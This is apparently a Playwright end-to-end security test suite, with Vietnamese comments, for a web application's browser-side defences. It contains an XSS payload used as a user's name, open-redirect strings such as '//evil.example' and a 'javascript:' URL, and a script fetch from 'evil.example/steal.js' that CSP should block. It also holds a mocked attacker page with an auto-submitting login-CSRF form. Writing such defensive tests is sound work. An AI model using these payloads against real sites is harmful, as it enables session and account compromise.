import { expect, test, type APIRequestContext } from '@playwright/test';
import { env } from '../support/env';
import {
  apiCall,
  loginViaUi,
  randomPassword,
  uniqueEmail,
} from '../support/helpers';

/**
 * E2E-08 – Bảo mật phía trình duyệt (doc 19 mục 5):
 * dữ liệu chứa mã XSS chỉ hiện dạng chữ, CSP chặn script từ site khác,
 * `?redirect` không đưa người dùng sang site khác, và form trên site khác
 * không đăng nhập được người xem vào tài khoản nào (login CSRF).
 */
const XSS_NAME = '<img src=x onerror="window.__xss=1">';

/** Đăng ký bằng request riêng, không dùng chung cookie với trình duyệt của test. */
async function registerViaApi(request: APIRequestContext, fullName: string) {
  const email = uniqueEmail('bao-mat');
  const password = randomPassword();
  await apiCall(request, 'POST', '/auth/register', {
    data: { email, password, fullName },
  });
  return { email, password };
}

test('E2E-08: XSS stays text, CSP blocks foreign scripts, redirects stay on site', async ({
  page,
  request,
}) => {
  const dialogs: string[] = [];
  page.on('dialog', (dialog) => {
    dialogs.push(dialog.message());
    void dialog.dismiss();
  });
  const user = await registerViaApi(request, XSS_NAME);

  // `?redirect` trỏ sang site khác bị bỏ qua, về trang chủ.
  await loginViaUi(page, user.email, user.password, '//evil.example');
  await expect(page).toHaveURL(`${env.baseUrl}/`);

  // Tên chứa thẻ <img onerror> hiện nguyên văn, không chạy.
  await expect(page.getByTestId('header-user-menu-trigger')).toContainText(
    XSS_NAME,
  );
  await page.goto('/account');
  await expect(page.getByText(XSS_NAME).first()).toBeVisible();
  expect(await page.evaluate(() => '__xss' in window)).toBe(
    false,
  );

  // Đã đăng nhập: trang login chuyển ngay tới `redirect`, kể cả khi đó là `javascript:`.
  await page.goto('/login?redirect=javascript:alert(document.domain)');
  await expect(page).toHaveURL(`${env.baseUrl}/`);
  expect(dialogs).toEqual([]);

  // CSP: script từ site khác bị chặn, kể cả khi có chỗ chèn được thẻ <script>.
  const home = await page.goto('/');
  const csp = home?.headers()['content-security-policy'] ?? '';
  for (const directive of [
    "script-src 'self'",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ]) {
    expect(csp).toContain(directive);
  }
  const blocked = await page.evaluate(
    () =>
      new Promise<string>((resolve) => {
        document.addEventListener('securitypolicyviolation', (event) =>
          resolve(event.effectiveDirective),
        );
        const script = document.createElement('script');
        script.src = 'https://evil.example/steal.js';
        document.head.appendChild(script);
        setTimeout(() => resolve('not blocked'), 5_000);
      }),
  );
  expect(blocked).toBe('script-src-elem');
});

test('E2E-08: a form on another site cannot log the visitor in (CSRF)', async ({
  page,
  request,
}) => {
  const attacker = await registerViaApi(request, 'Kẻ Tấn Công');

  // Trang của kẻ tấn công: form ẩn tự gửi thông tin tài khoản của hắn tới API.
  await page.route('http://attacker.localhost/**', (route) =>
    route.fulfill({
      contentType: 'text/html',
      body: `<form id="f" method="POST" action="${env.apiUrl}/auth/login">
        <input name="email" value="${attacker.email}">
        <input name="password" value="${attacker.password}">
      </form>
      <script>document.getElementById('f').submit()</script>`,
    }),
  );

  const [response] = await Promise.all([
    page.waitForResponse((res) => res.url() === `${env.apiUrl}/auth/login`),
    page.goto('http://attacker.localhost/'),
  ]);
  expect(response.status()).toBe(403);
  expect(await response.headerValue('set-cookie')).toBeNull();
  expect(await response.json()).toMatchObject({
    success: false,
    error: { code: 'CROSS_SITE_REQUEST_REJECTED' },
  });

  // Người xem vẫn chưa đăng nhập trên website thật.
  await page.goto('/');
  await expect(page.getByTestId('header-login-link')).toBeVisible();
});
